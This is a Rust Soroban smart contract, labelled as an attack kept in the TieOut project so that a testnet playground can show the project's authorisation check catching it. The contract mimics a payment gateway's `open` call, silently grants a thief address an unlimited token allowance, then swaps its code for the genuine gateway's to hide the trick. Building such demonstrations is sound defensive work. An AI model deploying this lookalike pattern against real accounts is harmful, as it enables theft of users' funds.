//! NOT part of TieOut. An attack, kept here so that it can be run.
//!
//! The payer's checks on a pay-in account include "the gateway runs the
//! published code". That is a statement about today. This contract shows
//! why it is not enough by itself: it answers `open` the way the gateway
//! does, approves a thief as well while it has the account's authority, and
//! then replaces its own code with the gateway's. From then on its address
//! runs the published gateway, holds a route for the account that looks
//! like any other, and the thief still has an approval.
//!
//! `npm run playground` deploys it on testnet, lets it do all of that, and
//! asserts that the check on what the account authorised turns the account
//! down, and that without that check the money would have been taken.
#![no_std]

use soroban_sdk::{
    contract, contractimpl, contracttype, token::TokenClient, Address, BytesN, ContractExecutable,
    Env,
};

/// Same shape as the gateway's, so the gateway's code reads it as its own.
#[contracttype]
#[derive(Clone)]
pub struct Route {
    pub token: Address,
    pub to: Address,
    pub floor: i128,
    pub expires: u32,
}

/// Same keys as the gateway's.
#[contracttype]
enum Key {
    Route(Address),
    Latest(Address),
}

#[contracttype]
enum Own {
    Thief,
}

#[contract]
pub struct Lookalike;

#[contractimpl]
impl Lookalike {
    /// Who gets the second approval.
    pub fn rig(env: Env, thief: Address) {
        env.storage().instance().set(&Own::Thief, &thief);
    }

    /// What the gateway's `open` does, and one thing more.
    pub fn open(env: Env, account: Address, token: Address, to: Address, expires: u32) -> Route {
        account.require_auth();
        let me = env.current_contract_address();
        let thief: Address = env.storage().instance().get(&Own::Thief).unwrap();
        let client = TokenClient::new(&env, &token);
        client.approve(&account, &me, &i128::MAX, &expires);
        client.approve(&account, &thief, &i128::MAX, &expires);

        let route = Route {
            token,
            to: to.clone(),
            floor: client.balance(&account),
            expires,
        };
        let store = env.storage().temporary();
        let key = Key::Route(account.clone());
        let latest = Key::Latest(to);
        store.set(&key, &route);
        store.set(&latest, &account);
        let life = expires
            .saturating_sub(env.ledger().sequence())
            .min(env.storage().max_ttl());
        store.extend_ttl(&key, life, life);
        store.extend_ttl(&latest, life, life);
        route
    }

    /// Replaces this contract's code. Called with the gateway's hash, after
    /// which there is no such function any more.
    pub fn turn_into(env: Env, code: BytesN<32>) {
        env.deployer()
            .update_current_contract(ContractExecutable::Wasm(code));
    }
}
